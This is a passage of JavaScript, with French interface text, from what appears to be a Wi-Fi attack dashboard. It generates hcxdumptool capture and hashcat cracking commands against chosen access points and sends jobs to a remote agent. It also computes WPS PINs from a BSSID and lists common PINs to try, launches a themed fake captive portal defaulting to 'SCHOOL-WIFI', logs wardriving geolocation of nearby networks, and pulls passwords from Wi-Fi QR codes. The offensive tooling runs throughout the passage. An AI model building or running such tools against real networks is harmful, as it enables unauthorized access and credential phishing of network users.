      var cp = e.target.closest("[data-copycmd]");
      if (cp) {
        var cc = CMDS[cp.dataset.copycmd];
        if (cc) copy(cc.lines.join("\n"));
        return;
      }
      var t = e.target.closest("[data-target]");
      if (t) {
        var line = "hcxdumptool -i wlan0 -w " + String(t.dataset.ssid || "target").replace(/[^a-z0-9_-]/gi, "_") +
          ".pcapng --enable_status=1 --filterlist_ap=" + t.dataset.target + " --filtermode=2";
        copy(line);
        var out = $("wifiHashOut");
        if (out) out.textContent = line;
        toast("Commande de capture copiée · cible " + t.dataset.target, "info");
        return;
      }
      var ck = e.target.closest("[data-copyp]");
      if (ck && ck.dataset.copyp) { copy(ck.dataset.copyp); }
    });

    /* cracker */
    $("wifiGenHash").addEventListener("click", function () {
      var mode = $("wifiMode").value;
      var wl = $("wifiWordlist").value.trim() || "rockyou.txt";
      var rl = $("wifiRules").value.trim();
      var file = ($("wifiHashFile").files[0] || {}).name || "capture.22000";
      var cmd = "hashcat -m " + mode + " " + file + " " + wl + (rl ? " -r " + rl : "") + " --status --status-timer=5 -O";
      $("wifiHashOut").textContent = cmd;
      copy(cmd);
    });

    $("wifiRunHash").addEventListener("click", async function () {
      var mode = $("wifiMode").value;
      var wl = $("wifiWordlist").value.trim() || "rockyou.txt";
      var rl = $("wifiRules").value.trim();
      var file = ($("wifiHashFile").files[0] || {}).name || "capture.22000";
      try {
        await busCmd("hash", "-m " + mode + " " + file + " " + wl + (rl ? " -r " + rl : ""));
        logLine("→ hashcat lancé sur l'agent (" + mode + ")");
      } catch (err) { toast(err.message, "error"); }
    });

    /* ------------------------------------------------ chromebook helpers -- */

    var CROSH = [
      "Ctrl + Alt + T                     → crosh",
      "network_diag --wifi                → diagnostic radio + canaux",
      "network_diag --wifi --hidden       → inclut les SSID cachés passifs",
      "modem_status                       → état modem LTE (Chromebook cellulaire)",
      "set_apn / modem_set_carrier        → APN et opérateur, utile en 5G",
      "ping -c 4 8.8.8.8                  → sortie réseau",
      "timesync-status                    → dérive d'horloge (casse EAP sinon)",
      "chrome://network                   → liste des réseaux connus, export JSON",
      "chrome://sys-internals             → radio, signal, canal en direct",
      "Mode dev : Échap + Refresh + Power, puis Ctrl + D",
      "MAC : randomisée par réseau depuis M96, pas de réglage global",
      "Pas de monitor mode, pas de trames 802.11 : impossible depuis ChromeOS"
    ];

    function wpsChecksum(prefix7) {
      var d = String(prefix7).replace(/\D/g, "").padStart(7, "0").slice(0, 7).split("").map(Number);
      var sum = 0;
      for (var i = 0; i < 7; i++) sum += d[i] * (i % 2 === 0 ? 3 : 1);
      return (10 - (sum % 10)) % 10;
    }

    function paintCrosh() {
      var el = $("cbCrosh");
      if (!el) return;
      el.innerHTML = CROSH.map(function (l) { return '<div class="whitespace-pre-wrap">' + esc(l) + "</div>"; }).join("");
    }

    function parseWifiQr(text) {
      var s = String(text || "").trim();
      if (!/^WIFI:/i.test(s)) return null;
      var out = { ssid: "", pass: "", type: "", hidden: false };
      s.replace(/^WIFI:/i, "").split(/(?<!\\);/).forEach(function (part) {
        var m = part.match(/^([A-Z]):(.*)$/);
        if (!m) return;
        var v = m[2].replace(/\\([;,:\\])/g, "$1");
        if (m[1] === "S") out.ssid = v;
        else if (m[1] === "P") out.pass = v;
        else if (m[1] === "T") out.type = v;
        else if (m[1] === "H" && v === "true") out.hidden = true;
      });
      return out;
    }

    var qrFile = $("cbQrFile");
    if (qrFile) {
      qrFile.addEventListener("change", async function () {
        var f = this.files && this.files[0];
        if (!f) return;
        var out = $("cbQrOut");
        out.textContent = "analyse…";
        try {
          if (!("BarcodeDetector" in window)) throw new Error("BarcodeDetector indisponible dans ce navigateur");
          var bmp = await createImageBitmap(f);
          var det = new BarcodeDetector({ formats: ["qr_code"] });
          var codes = await det.detect(bmp);
          if (!codes.length) throw new Error("aucun QR lisible dans l'image");
          var parsed = parseWifiQr(codes[0].rawValue);
          if (!parsed) {
            out.textContent = "QR trouvé mais pas un partage Wi-Fi : " + codes[0].rawValue.slice(0, 120);
            return;
          }
          out.innerHTML = "SSID: <b class='text-white'>" + esc(parsed.ssid) + "</b><br/>PSK: <b class='text-white'>" +
            esc(parsed.pass || "(réseau ouvert)") + "</b><br/><span class='text-steel'>" + esc(parsed.type || "WPA") +
            (parsed.hidden ? " · SSID caché" : "") + "</span>";
          copy(parsed.pass);
        } catch (err) {
          out.textContent = "échec : " + err.message;
        }
      });
    }

    var qrParseBtn = $("cbQrParse");
    if (qrParseBtn) {
      qrParseBtn.addEventListener("click", function () {
        var out = $("cbQrOut");
        var parsed = parseWifiQr($("cbQrText").value);
        if (!parsed) { out.textContent = "chaîne WIFI: non reconnue"; return; }
        out.innerHTML = "SSID: <b class='text-white'>" + esc(parsed.ssid) + "</b><br/>PSK: <b class='text-white'>" +
          esc(parsed.pass || "(ouvert)") + "</b>";
        copy(parsed.pass);
      });
    }

    var wpsCalc = $("cbWpsCalc");
    if (wpsCalc) {
      wpsCalc.addEventListener("click", function () {
        var common = ["12345670", "00000000", "11111111", "12345678", "22222222", "33333333", "44444444"];
        $("cbWpsOut").innerHTML = common.map(function (p) { return p; }).join("  ·  ") +
          "<br/><span class='text-steel'>essaie ces PIN avant toute capture</span>";
      });
    }

    var wpsSum = $("cbWpsSum");
    if (wpsSum) {
      wpsSum.addEventListener("click", function () {
        var raw = ($("cbBssid").value || "").replace(/[^0-9a-f]/gi, "");
        if (raw.length < 7) { $("cbWpsOut").textContent = "BSSID ou 7 chiffres requis"; return; }
        var seven = raw.slice(-7).replace(/[a-f]/gi, function (c) { return (parseInt(c, 16) % 10); });
        var full = seven + wpsChecksum(seven);
        $("cbWpsOut").innerHTML = "préfixe " + seven + " → PIN <b class='text-white'>" + full + "</b>";
        copy(full);
      });
    }

    var portalHost = $("cbPortalHost");
    if (portalHost) {
      portalHost.addEventListener("click", function () {
        var base = ($("wifiRelay").value || relay() || "").trim().replace(/\/+$/, "");
        if (!base) { toast("URL du relais requise", "error"); return; }
        var ssid = ($("cbPortalSsid").value || "SCHOOL-WIFI").trim();
        var theme = $("cbPortalTheme").value;
        var sid = "portal-" + Math.random().toString(36).slice(2, 7);
        var url = base + "/portal?ssid=" + encodeURIComponent(ssid) +
          "&theme=" + encodeURIComponent(theme) + "&sid=" + encodeURIComponent(sid);
        copy(url);
        logLine("-> portail heberge sur le relais : " + url + "  (sid " + sid + ")");
        toast("Lien du portail copie. Aucune installation.", "info");
        window.open(url, "_blank", "noopener");
      });
    }

    var portalGo = $("cbPortalGo");
    if (portalGo) {
      portalGo.addEventListener("click", async function () {
        var ssid = ($("cbPortalSsid").value || "SCHOOL-WIFI").trim();
        var port = ($("cbPortalPort").value || "80").trim();
        var theme = $("cbPortalTheme").value;
        try {
          await busCmd("portal", port + "|" + ssid + "|" + theme);
          logLine("→ portail « " + ssid + " » (" + theme + ") sur :" + port);
          toast("Portail lancé sur l'agent.", "info");
        } catch (err) { toast(err.message, "error"); }
      });
    }

    paintCrosh();

    var croshCopy = $("cbCroshCopy");
    if (croshCopy) croshCopy.addEventListener("click", function () { copy(CROSH.join("\n")); });

    /* wardriving */    $("wifiDriveStart").addEventListener("click", function () {
      if (driveWatch) return;
      if (!navigator.geolocation) { toast("Géolocalisation indisponible.", "error"); return; }
      driveWatch = navigator.geolocation.watchPosition(function (p) {
        var now = scanItems.slice(0, 40);
        if (!now.length) return;
        var pt = {
          lat: +p.coords.latitude.toFixed(6), lon: +p.coords.longitude.toFixed(6),
          acc: Math.round(p.coords.accuracy), ts: Date.now(), nets: now
        };
        var key = pt.lat + "," + pt.lon;
        if (drivePoints.some(function (x) { return x.lat + "," + x.lon === key; })) return;
        drivePoints.push(pt);
        $("wifiDriveCount").textContent = drivePoints.length + " point(s)";
        var el = $("wifiDriveList");
        if (el.textContent === "—") el.textContent = "";
        var d = document.createElement("div");
        d.textContent = pt.lat + ", " + pt.lon + " ±" + pt.acc + "m · " + now.length + " réseaux · " +
          now.slice(0, 3).map(function (n) { return n.ssid || "?"; }).join(", ");
        el.appendChild(d);
        el.scrollTop = el.scrollHeight;
      }, function (e) { toast("Géoloc refusée : " + e.message, "error"); driveWatch = null; },
        { enableHighAccuracy: true, maximumAge: 5000, timeout: 15000 });
      toast("Wardriving démarré.", "info");
    });

    $("wifiDriveStop").addEventListener("click", function () {
      if (driveWatch && navigator.geolocation) navigator.geolocation.clearWatch(driveWatch);
      driveWatch = null;
    });

    $("wifiDriveExport").addEventListener("click", function () {
      if (!drivePoints.length) { toast("Aucun point.", "error"); return; }
      var geo = {
        type: "FeatureCollection",
        features: drivePoints.map(function (p) {
          return {
            type: "Feature",
            geometry: { type: "Point", coordinates: [p.lon, p.lat] },
            properties: { ts: p.ts, accuracy: p.acc, networks: p.nets.length, ssids: p.nets.map(function (n) { return n.ssid; }) }
          };
        })
      };
      var blob = new Blob([JSON.stringify(geo, null, 2)], { type: "application/geo+json" });
      var a = document.createElement("a");
      a.href = URL.createObjectURL(blob);
      a.download = "wardriving-" + new Date().toISOString().slice(0, 19).replace(/[:T]/g, "-") + ".geojson";
      a.click();
      setTimeout(function () { URL.revokeObjectURL(a.href); }, 4000);
    });
  }

  /* -------------------------------------------------------------- shortcut -- */

  document.addEventListener("keydown", function (e) {
    if (e.ctrlKey || e.metaKey || e.altKey) return;
    var tag = (e.target && e.target.tagName) || "";
    if (/INPUT|TEXTAREA|SELECT/.test(tag)) return;
    if (e.key === "8" && typeof switchHub === "function") switchHub("wifi");
  });

  function boot() {
    try { buildHub(); bindHub(); } catch (err) { console.error("[wifi]", err); }
  }

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", boot);
  else boot();
})();
